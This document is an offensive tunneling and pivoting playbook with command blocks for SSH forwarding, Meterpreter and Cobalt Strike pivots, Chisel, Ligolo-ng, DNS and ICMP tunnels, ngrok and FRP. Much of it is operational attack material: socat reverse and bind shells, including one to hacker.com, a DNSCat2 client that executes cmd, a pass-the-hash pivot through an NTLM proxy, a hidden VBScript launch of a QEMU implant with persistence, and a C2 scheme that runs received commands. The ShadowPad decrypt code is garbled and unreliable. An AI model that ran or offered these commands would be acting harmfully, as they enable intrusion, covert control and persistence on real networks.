# Tunneling & Port Forwarding Field Playbook

## Proxy-aware scanning with Nmap

**When to use:** The scanner sits behind a SOCKS proxy and the target must be probed without sending UDP/ICMP discovery.

1. Precondition: nmap proxy support carries TCP only; it does not affect ping, port, or OS-detection scans.
2. Disable host discovery and force a TCP connect scan.
3. Always pair with `-n` when the proxy resolves names for you.

```
nmap -n -Pn -sT -p 445,3389,5985 <target>
```

## OpenSSH port forwarding

**When to use:** You hold valid SSH credentials (key or password) on a host and need to reach a service it can see.

| Mode | Flag | Listener location | Egress location |
|---|---|---|---|
| Local | `-L` | your client | SSH server side |
| Remote | `-R` | SSH server | your client side |
| Dynamic (SOCKS) | `-D` | your client | SSH server side |

1. Local forward — bind port on your box, connect from the SSH host.
2. Remote forward — bind on the SSH host; the explicit bind address controls reachability.
3. Dynamic forward — SOCKS4/5 listener; all connections exit from the compromised host.

```
ssh -i ssh_key -L 127.0.0.1:631:127.0.0.1:631 -N -f -l www-data user@compromised_host
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1
ssh -f -N -D 127.0.0.1:1080 user@compromised_host
```

4. X11: `-Y` is trusted forwarding and faster than `-X`; `-C` compresses forwarded data.

```
ssh -Y -C -i ssh_key user@target
```

5. Cleanup: use `-N` (no shell) and `-f` (background) so the tunnel survives without a terminal.

## Multi-hop SSH with ProxyJump

**When to use:** Two or more bastions separate you from the final target, and you do not want a second SSH client on the jump box.

1. Precondition: SSH client on the target path must accept `ProxyJump` (OpenSSH ≥ 7.3) and each hop must accept the next hop's key.
2. Reach the final server through the chain.
3. Build a SOCKS proxy — forwarding options belong to the *final* connection, so the listener exits from the final target, not from the first bastion.
4. Put jump-host-only options in `~/.ssh/config`; command-line options for the destination are not applied to intermediates.

```
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

## SSH reverse forwarding through a DMZ

**When to use:** You need internal hosts to reach back to your listener through a compromised DMZ host.

1. Precondition on the DMZ `sshd_config`: `GatewayPorts yes` (default is `no`); the target port must be open and unprivileged.
2. Open the reverse forward from the DMZ to your machine.
3. Deliver the reverse-shell payload to the DMZ's internal IP on that port.

```
ssh -i dmz_key -R 0.0.0.0:443:0.0.0.0:7000 root@10.129.203.111 -vN
```

```
echo "GatewayPorts yes" >> /etc/ssh/sshd_config
```

## SSH layer-3 VPN tunnel

**When to use:** You need to route an entire subnet through a compromised host rather than a single port.

1. Precondition: server `sshd_config` must allow `PermitTunnel yes` and `PermitRootLogin yes` (or an account with access to `/dev/net/tun`).
2. Create the tunnel device on both ends.
3. Assign the peer addresses and bring the interfaces up.
4. Enable forwarding and NAT on the server side.
5. Add the route on the client side.

```
ssh root@server -w any:any
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0
ip link set tun0 up
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0
ip link set tun0 up
```

```
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
route add -net 10.0.0.0/16 gw 1.1.1.1
```

## Terrapin (CVE-2023-48795) considerations

**When to use:** Before relying on an SSH forward as a protected channel.

1. OpenSSH 9.6+ implements the strict-KEX extension that counters Terrapin's early transport integrity attack.
2. Update both peers; older implementations need vendor patches — a forwarded channel is not protected by one side's version alone.

## sshuttle transparent subnet proxy

**When to use:** You need arbitrary traffic to a whole subnet tunnelled over SSH without configuring routes manually.

1. Precondition: `pip install sshuttle`; python on both ends; the SSH host must be able to reach the target subnet.
2. Run for a single subnet.
3. For full interception use daemon mode `-D`, and supply your own SSH command for key auth.

```
sshuttle -r user@host 10.10.10.10/24
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
```

## Meterpreter pivoting

**When to use:** You hold a live Meterpreter session and want to pivot or expose a SOCKS proxy.

1. Port-to-port forward inside the session.
2. SOCKS proxy with a route: add the route first, then load `auxiliary/server/socks_proxy` (default port 1080).
3. Authoritative route via `post/multi/manage/autoroute` (set `SESSION`, `SUBNET`, `NETMASK`), then the SOCKS module with `VERSION 4a`.
4. Point proxychains at the local listener.

```
portfwd add -l 8888 -p 4444 -r 10.10.10.14
```

```
background
route add 10.10.10.14 255.255.255.0 8
use auxiliary/server/socks_proxy
run
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf
```

```
background
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 10.1.13.0
set NETMASK 255.255.255.0
run
use auxiliary/server/socks_proxy
set VERSION 4a
run
```

## Cobalt Strike Beacon pivoting

**When to use:** You have a Beacon and want SOCKS or port forwards from either the Team Server or the Beacon host.

1. SOCKS: open the port in the Team Server on the interfaces that should route through the Beacon.
2. Scan through it with proxychains.
3. `rportfwd` — the port is opened on the *Beacon host*; traffic goes Beacon → Team Server → target.
4. `rportfwd_local` — the port is opened on the Beacon host but traffic is relayed from the *Cobalt Strike client* → target.

```
beacon> socks 1080
[+] started SOCKS4a server on: 1080
```

```
proxychains nmap -n -Pn -sT -p 445,3389,5985 10.10.17.25
```

```
beacon> rportfwd 9001 10.10.17.25 445
beacon> rportfwd stop 9001
beacon> rportfwd_local 9002 10.10.17.25 445
beacon> rportfwd_local stop 9002
```

5. Notes: Beacon's reverse forward is for tunnelling to the Team Server, not relaying between two machines; traffic rides inside C2/P2P traffic; high ports avoid privileged-port restrictions but OS policy and existing listeners still apply.

## Yggdrasil userspace overlay with yggstack

**When to use:** You need an encrypted IPv6 mesh pivot with no TUN device and no admin rights.

1. Precondition: the pivot must reach a configured peer; the operator endpoint must also join the mesh to reach the overlay address.
2. Generate a config and add a reachable peer URI to the `Peers` section.
3. Choose SOCKS listener mode or remote-port exposure mode.
4. Remote mode exposes a service bound to `127.0.0.1:8080` on port 18080 of the node's overlay address — not on the ordinary internet.
5. Precondition: on a public mesh any overlay node may reach the exposed service, so peer connectivity is not an access boundary. The overlay obscures final destination from an ordinary egress view but not peer connections or the source IP seen by direct peers — it is not anonymity.

```
./yggstack -genconf > yggdrasil.conf
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

## Tailcat accountless userspace forwarding

**When to use:** You want Tailscale's data plane without an account, a control plane, admin rights, route installation, or DNS changes.

1. On the remote node, start `serve` for the port already listening and record the printed address.
2. On the client, forward a local port to it; the local bind is `127.0.0.1:18080` by default.
3. Treat the printed address as a credential: it embeds the server's WireGuard public key and (in current releases) a pre-shared key, so anyone holding it can connect. Use `serve --allow` to restrict clients.
4. Precondition: a saved default key makes plain `serve` reuse a stable address across runs — verify the startup message. An ephemeral address dies with the server process.
5. Transport is direct UDP or DERP relay; this does not remove the network activity.

```
tailcat serve 4444
tailcat forward 18080:4444
```

## BOFScale CDN-fronted in-process tailnet

**When to use:** You need a tailnet inside a Windows implant without a TUN driver or service, fronted by a CDN.

1. Preconditions on the CDN/origin: preserve WebSocket upgrades for `/ts2021` and `/derp`, forward `/key` as plain HTTP, and disable internal read/write timeouts (relay sessions stay open indefinitely).
2. Preconditions on the Headscale config: enable `verify_clients`, publish only the operator's embedded DERP map, and leave `derp.urls` empty to block fallback to Tailscale-operated relays.
3. Start the operator-side stack.
4. Start `tailscaled` as an async BOF and copy the printed pipe name; then bring up, advertise routes, and run the bridge.
5. Precondition: both operator node and implant must use the patched binaries — stock Tailscale cannot traverse this CDN design.

```
HEADSCALE_HOSTNAME=<host> docker compose up
tailscaled
tailscale --socket '\\.\pipe\<pipe-name>' up --auth-key <key> --login-server https://<host>
tailscale --socket '\\.\pipe\<pipe-name>' set --advertise-routes <cidr>
socksportfwd --t --tp 8888 --p 8888
```

6. Daemon defaults: `-tun=userspace-networking`, `-state mem:`, `-no-logs-no-support`; pipe opened with `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` and header `Tailscale-Cap: 125`.
7. Cleanup: never unload a manually mapped Go BOF-PE after shutdown — runtime/GC goroutines keep executing from unmapped memory. Run `tailscaled` in a sacrificial process and kill that process.
8. Detection: Go runtime in a non-Go process, UUID pipe with SDDL `D:(A;;GA;;;WD)`, unexpected `0.0.0.0:1080` SOCKS listener, long-lived TLS WebSockets to CDN addresses; with TLS inspection flag `Sec-WebSocket-Protocol: derp` or `ts2021` from a non-authorized process.

## reGeorg web tunnel

**When to use:** The target has an existing web server you can drop a PHP/JSP/ASPX/ASHX endpoint onto.

1. Upload one supported endpoint (`tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp`, `tunnel.php`) to the web root.
2. Start the local proxy pointing at the uploaded endpoint.

```
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel over HTTP

**When to use:** You need TCP/UDP tunnelling through an HTTP-only path; client and server builds must match.

1. Reverse SOCKS: server runs `--reverse` on your side, victim connects with `R:socks`.
2. Forward SOCKS (server is the victim): server needs `--socks5` and an exposed port 8080; the client asks for `socks`.
3. Reverse port forward: server `--reverse`, client requests `R:<bind>:<dst>`.

```
./chisel server -p 8080 --reverse
./chisel-x64.exe client 10.10.14.3:8080 R:socks
```

```
./chisel server -v -p 8080 --socks5
./chisel client -v 10.10.10.10:8080 socks
```

```
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505
```

## wstunnel over WebSocket / HTTP2 / WebTransport

**When to use:** Egress allows only WebSocket or HTTP/2 — e.g. a corporate proxy or CDN — and you need TCP/UDP/SOCKS forwards.

1. Precondition: server needs a certificate valid for the pivot hostname; use `--tls-verify-certificate` on the client (mTLS optional).
2. Reverse SOCKS: server on your side, pivot connects outbound with `-R`; the SOCKS5 listener lands on the server, connections originate from the pivot network.
3. Reverse static forward: exposes `10.10.10.20:445` as seen by the pivot on your loopback port 8445.
4. Transport selection table:

| Client URL | Server requirement | Notes |
|---|---|---|
| `wss://` | TLS WebSocket | default; survives CDNs |
| `https://` | HTTP/2 | buffering or HTTP/1 conversion breaks the stream; expose the server directly |
| `wts://` | `--enable-webtransport` + UDP open | cannot traverse a CONNECT proxy |

5. To cross an explicit HTTP proxy use `-p http://user:pass@proxy:8080`; use `socks5h://` in curl to resolve names beyond the tunnel.
6. Never treat the embedded self-signed cert as privacy protection; keep listeners on loopback unless remote access is intended.

```
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443
wstunnel client --tls-verify-certificate -R 'socks5://127.0.0.1:1080' wss://pivot.example:443
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
wstunnel client --tls-verify-certificate -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

## Ligolo-ng

**When to use:** You want a full routed pivot with a TUN interface on the operator side and no kernel module on the target.

1. Precondition: `proxy` runs on your side with `-selfcert` to auto-generate TLS certs; the agent must be given the proxy's certificate fingerprint.
2. Start proxy, create interface, print fingerprint, start the agent with `-accept-fingerprint`.
3. Select the session, start the tunnel, add a route (e.g. `/` or a specific subnet), list interfaces.
4. Agent-side listeners: create a TCP listener on the agent and forward to a proxy-side address.
5. Reach agent-local services by routing the reserved `240.0.0.0/4` range to the interface.

```
sudo ./proxy -selfcert
interface_create --name "ligolo"
certificate_fingerprint
./agent -connect 127.0.0.1:11601 -v -accept-fingerprint
session
1
tunnel_start --tun "ligolo"
ifconfig
interface_add_route --name "ligolo" --route /
interface_list
```

```
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
listener_list
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## rpivot (reverse SOCKS, optional NTLM proxy)

**When to use:** The victim must initiate the tunnel outbound and you need SOCKS4 on your own loopback.

1. Start the attacker-side server exposing a loopback proxy.
2. Run the client from the victim.
3. Optional: route the pivot through an NTLM-authenticating proxy using cleartext credentials or an NT hash.

```
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
victim> python client.py --server-ip <ip> --server-port 9999
victim> python client.py --server-ip <ip> --server-port 9999 --ntlm-proxy-ip <ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
victim> python client.py --server-ip <ip> --server-port 9999 --ntlm-proxy-ip <ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## Socat relays

**When to use:** No SSH available and you need a bind shell, reverse shell, or simple port relay on either Linux or Windows.

1. Bind shell: victim listens, attacker connects to a raw tty.
2. Reverse shell: attacker listens on a raw tty, victim connects out.
3. Port-to-port relay with fork.
4. Port-to-port via SOCKS4A proxy.
5. Reverse shell over OpenSSL with mutual client certs; meterpreter listener on 3333 behind the TLS listener.
6. Traverse a non-authenticated proxy with socat's `PROXY` address type in place of the direct `TCP:` target.

```
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:127.0.0.1:1337
```

```
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:127.0.0.1:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

```
socat TCP4-LISTEN:8080,fork TCP4:127.0.0.1:9090 &
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

```
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
victim> OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

7. Generate the SSL cert pair on both sides first:

```
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

8. Remote port-to-port (victim SSH on 443, attacker relays 443 → 2222):

```
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr
victim> while true; do socat TCP4:127.0.0.1:443 TCP4:127.0.0.1:22 ; done
attacker> ssh localhost -p 2222 -l www-data -i vulnerable
```

## Plink.exe on Windows

**When to use:** Windows target with no OpenSSH client but PuTTY present, and you need a reverse forward.

1. Precondition: the SSH service and port must be open; use uppercase `-P` for the SSH port.
2. Prefer key auth or `-pwfile`; `-pw` exposes the password in the process list.
3. Answer the host-key prompt (`echo y`) on first connect.

```
echo y | plink.exe -l www-data -pw P@ssw0rd -R 9090:127.0.0.1:9090 10.11.0.41
echo y | plink.exe -l root -pw P@ssw0rd -P 2222 -R 9090:127.0.0.1:9090 10.11.0.41
```

## netsh interface portproxy on Windows

**When to use:** Native persistent TCP forward on a Windows host where the firewall already permits the port.

1. Precondition: an account with rights to create portproxy rules; the host firewall must also permit the listening port (portproxy does not open it).
2. Add, verify, and later delete the rule.

```
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444 protocol=tcp
netsh interface portproxy show v4tov4
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

3. Install remotely via Task Scheduler with admin credentials (Impacket atexec) to relay to internal SMB.

```
atexec.py 'DOMAIN/USER:PASSWORD'@<target> 'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

4. Cleanup: enumerate with `netsh interface portproxy show v4tov4` and delete explicitly.

## SocksOverRDP + Proxifier

**When to use:** You have RDP access to the target and want a SOCKS5 proxy without installing a driver.

1. Precondition: RDP Dynamic Virtual Channels enabled; SocksOverRDP x64 binaries.
2. Register the client plugin on your machine.
3. Connect with `mstsc.exe`; the client listens on `127.0.0.1:1080`.
4. Upload and run `SocksOverRDP-Server.exe` on the RDP target.
5. Confirm the listener locally.
6. In Proxifier: Profile → Proxy Servers → add the SOCKS IP/port; Profile → Proxification Rules → add the program and target IP/port rules.

```
regsvr32.exe SocksOverRDP-Plugin.dll
SocksOverRDP-Server.exe
netstat -antb | findstr 1080
```

## RDP virtual-channel hunting

**When to use:** You need to detect RDP-based tunnels on a network you monitor.

1. Channel creation and closure are logged in `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` as event IDs 132 and 148.
2. Look for `rdp2tcp` and rare/random channel names; compare against expected `XPSRD`, `cliprdr`, `Microsoft::Windows::RDS::DisplayControl`.

## Tunneling through an NTLM proxy

**When to use:** The only egress path is an NTLM-authenticating proxy.

1. OpenVPN (2.7) with an auth file and the `ntlm2` method — proxy traversal, not an authentication bypass.
2. Cntlm: configure upstream proxy credentials and a local tunnel port, then point your tool at the local port.

```
http-proxy 8080 ntlm2
```

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:127.0.0.1:443
```

3. Example: victim SSH on 443, attacker connects via local port 2222; the same works with a meterpreter payload calling `localhost:443`.

## Iodine DNS tunnel

**When to use:** Only DNS egress is available and you can host authoritative DNS for a domain.

1. Precondition: privileges to create a TUN interface on both ends; DNS control of the tunnel domain.
2. Run the server (server IP becomes your tunnel IP), then the client with `-r` for raw mode.
3. DNS transport is high-overhead; compress an SSH session over it and open a SOCKS proxy.

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
```

```
ssh user@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

## DNSCat2

**When to use:** Encrypted C2 over DNS, or DNS-based port forwarding.

1. Server on your side, client on the target.
2. Internal/CTF variant with a custom DNS host and `--no-cache`.
3. PowerShell client module.
4. Port forwarding from the interactive `listen` command.

```
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

```
session -i
listen 127.0.0.1:8080 10.0.0.20:80
```

## Proxychains DNS handling

**When to use:** Internal names must resolve beyond the pivot.

1. Precondition: proxychains-ng hooks only dynamically linked TCP — no UDP, no ICMP.
2. Inspect the installed `proxychains.conf` and its resolver helper; do not assume a fixed public resolver.
3. Legacy `proxyresolv` scripts expose `PROXY_DNS_SERVER`; set it to a resolver reachable from the pivot.

```
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf
```

## Custom DNS TXT / HTTP JSON C2 (AK47C2)

**When to use:** You need a low-profile channel over DNS TXT and plain HTTP POST only.

1. DNS mode (AK47DNS): random 5-character SessionID; prefix `1` for task requests and `2` for results; concatenate flags, SessionID, computer name; XOR each field with ASCII key `VHBD@H`, hex-encode, join with dots, terminate in the attacker domain.
2. Requests use TXT (`DnsQuery()`) with an `MG` fallback. Responses over 0xFF bytes are fragmented into 63-byte pieces with `s`, `t`, `p` markers so the server can reorder them.
3. HTTP mode (AK47HTTP): build the JSON envelope, XOR with `VHBD@H`, hex-encode, POST to `/` with `Content-Type: text/plain`; the reply is decoded and the `cmd` field is executed via `cmd.exe /c 2>&1`.

```
{"cmd":"","cmd_id":"","fqdn":" ","result":"","type":"task"}
```

```
.a . .update.updatemicfosoft.com
```

4. Detection: TXT queries whose first label is long hex and always ends in one rare domain; a constant XOR key is trivial to match in YARA (`6?56484244?484`, i.e. `VHBD@H` in hex); flag `text/plain` POST bodies that are pure hex and even-length.
5. Compliance with the 63-octet label limit does not equal stealth — rare domains, long hex labels, and query volume remain signals.

## ICMP tunneling with hans

**When to use:** ICMP is the only permitted protocol.

1. Precondition: privileges to create a TUN device on both ends; ICMP echo allowed in both directions.
2. Server first (its IP becomes the tunnel's server address), then client.
3. After the link is up the client appears as the server's next address.

```
./hans -v -f -s 1.1.1.1 -p P@ssw0rd
./hans -f -c -p P@ssw0rd -v
ping 1.1.1.100
```

## ptunnel-ng

**When to use:** TCP over ICMP where hans is unavailable.

1. Precondition: the server (victim side) must be able to receive ICMP; build from source with `autogen.sh`.
2. Server: run the daemon. Client: `-p` proxy, `-l` local port, `-r` destination host, `-R` destination port.
3. Reach SSH over the tunnel, then layer a SOCKS proxy on that SSH session.

```
sudo ./autogen.sh
sudo ptunnel-ng
sudo ptunnel-ng -p -l 2222 -r 127.0.0.1 -R 22
ssh -p 2222 -l user 127.0.0.1
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

**When to use:** You need a public URL for a local HTTP service, or a public TCP endpoint, with an account and token.

1. Install, then `ngrok config edit` to paste the authtoken.
2. TCP tunnel to a local port; the resulting hostname/port varies per endpoint and account.
3. HTTP tunnel with `--host-header=rewrite` for virtual-host services; add `--auth` if required.
4. Static file exposure over HTTP.
5. HTTP request inspection interface at `http://127.0.0.1:4040` (HTTP traffic only) — useful for XSS/SSRF/SSTI validation.
6. Agent Config v2 named tunnels: start with `ngrok start <name>`.

```
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
./ngrok config edit
./ngrok tcp 4444
./ngrok http localhost:8080 --host-header=rewrite
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
./ngrok http file:///tmp/httpbin/
```

```
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## Microsoft Dev Tunnels

**When to use:** You must publish an RDP service without opening a new inbound listener on the perimeter.

1. Precondition: tunnels are authenticated by default; the connecting user must be an authorized tunnel user.
2. On the pivot, host the local port and record the printed tunnel ID.
3. On the operator host, connect and recreate the port locally, then use the RDP client.

```
devtunnel host -p 3389
devtunnel connect
xfreerdp /u: <user> /v:127.0.0.1:3389
```

4. The endpoint lives under `*.devtunnels.ms`; it can be layered with an RDP virtual-channel tunnel (e.g. rdp2tcp) for arbitrary TCP pivoting.
5. Detection: correlate Dev Tunnels CLI execution with DNS/TLS to `*.devtunnels.ms` and unexpected RDP virtual-channel events.

## Cloudflared (Cloudflare Tunnel)

**When to use:** You need an outbound-only tunnel to a public URL or a managed named tunnel with DNS.

1. Quick tunnel for HTTP dev services.
2. Precondition: `--socks5` means the *origin* speaks SOCKS5 — it does not create a local SOCKS listener; for managed tunnels use `originRequest.proxyType: socks`.
3. Managed tunnel: create, route DNS, then run with a locally managed config.
4. The connector negotiates QUIC with HTTP/2 fallback — do not assume TCP/443.

```
cloudflared tunnel --url http://localhost:8080
cloudflared tunnel --url socks5://localhost:1080 --socks5
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
cloudflared tunnel run mytunnel
```

```
tunnel:
  credentials-file: /root/.cloudflared/<tunnel-id>.json
  url: http://127.0.0.1:8000
```

## FRP (Fast Reverse Proxy)

**When to use:** You need a Go reverse proxy supporting TCP/UDP/HTTP/STCP/TCPMUX/XTCP; XTCP needs NAT hole punching to succeed.

1. Classic reverse TCP tunnel: run `frps` on your side, `frpc` on the victim with a TOML proxy definition.
2. Precondition (v0.53.0+): the SSH Tunnel Gateway lets the target use stock OpenSSH with no frpc binary — enable `sshTunnelGateway.bindPort` on frps.

```
./frps -c frps.toml
./frpc -c frpc.toml
```

```
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name = "rdp"
type = "tcp"
localIP = "127.0.0.1"
localPort = 3389
remotePort = 5000
```

```
sshTunnelGateway.bindPort = 2200
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

## STUN-assisted UDP back-connects

**When to use:** You are designing a NAT-traversal beacon, not a ready-made tool.

1. A STUN Binding request reveals the server-reflexive IP/port; periodic traffic keeps the NAT binding alive.
2. A public STUN server is not a relay for arbitrary control packets.
3. Observed pattern: reuse the same UDP socket for a short control datagram, then open a separate outbound TCP connection to fetch and execute commands after the trigger arrives.
4. Preconditions for reachability: the controller must share the mapping, and the NAT's filtering policy must accept the controller's endpoint — address/port-dependent filtering may accept the STUN server's replies and drop the controller's.
5. Successful STUN replies do not prove the control channel is reachable.

## Covert tunnels with QEMU user-mode networking

**When to use:** You need a guest-hosted implant whose host process is the only host-visible artifact.

1. Precondition: QEMU user-mode networking needs no root; `-netdev user,hostfwd=` redirects host TCP/UDP/UNIX to the guest.
2. The disk image is a real qcow2 file, not an in-RAM disk.
3. Host port 2222 is forwarded to guest 22 transparently — the SSH server inside the VM handles everything that arrives.
4. Launch stealthily via VBScript; `cscript.exe //B` keeps the window hidden.
5. In-guest persistence on Tiny Core: payload at `/opt/123.out`, trigger appended to `/opt/bootlocal.sh`, `home/tc` and `opt` listed in `/opt/filetool.lst` so the payload is packed into `mydata.tgz` on shutdown.

```
qemu-system-x86_64.exe ^
-m 256M ^
-drive file=tc.qcow2,if=ide ^
-netdev user,id=n0,hostfwd=tcp::2222-:22 ^
-device e1000,netnet=n0 ^
-nographic
```

```
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

```
while ! ping -c1 45.77.4.101; do sleep 2; done
/opt/123.out
```

6. Telemetry: the host still exposes the QEMU process, qcow2 image, and any host-forwarded listener. Host-only process scans may miss guest processes, but virtualization is not guaranteed evasion — network, QEMU, and image telemetry still expose it.
7. Defender: alert on QEMU/VirtualBox/KVM binaries in user-writable paths, block outbound from `qemu-system*.exe`, and hunt rare listening ports (2222, 10022) bound right after a QEMU launch.

## IIS/HTTP.sys relay nodes (ShadowPad pattern)

**When to use:** You control a compromised perimeter web server and want to turn it into a relay/backdoor node.

1. Module calls `HttpAddUrl` for each semicolon-separated URL prefix (wildcards in host + path); matching requests hit the handler, non-matching requests fall through to normal IIS.
2. Config defaults fall back to believable IIS values so benign traffic keeps correct branding.
3. Encryption: the first two body bytes carry the PRNG seed; every subsequent byte is XOR-ed with the keystream before parsing.
4. Relay orchestration: maintain "servers" (upstream) and "clients" (downstream implant) lists, prune entries without heartbeat within ~30 s, pair the first healthy server with the first healthy client and pipe bytes until one side closes.
5. Debug telemetry (optional) records source IP, destination IP, and bytes forwarded per pairing — investigators use it to rebuild the mesh.

```
def decrypt_first_packet(buf):
    seed = buf[0] | (buf[1] > 16) & 0xFFFF
    num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
    out[i] ^= num & 0xFF
    return out
```

```
Server: Microsoft-IIS/10.0
DocumentRoot: C:\inetpub\wwwroot
ErrorPage: C:\inetpub\custerr\en-US\404.htm
```

## Additional tunnels worth checking

| Tool | Purpose |
|---|---|
| ssf (securesocketfunneling) | Multi-hop proxy chains over TLS/SSH |
| 3proxy | SOCKS/HTTP proxy server, port mapping, redirection |
| YARP | .NET reverse-proxy toolkit for custom relay logic |
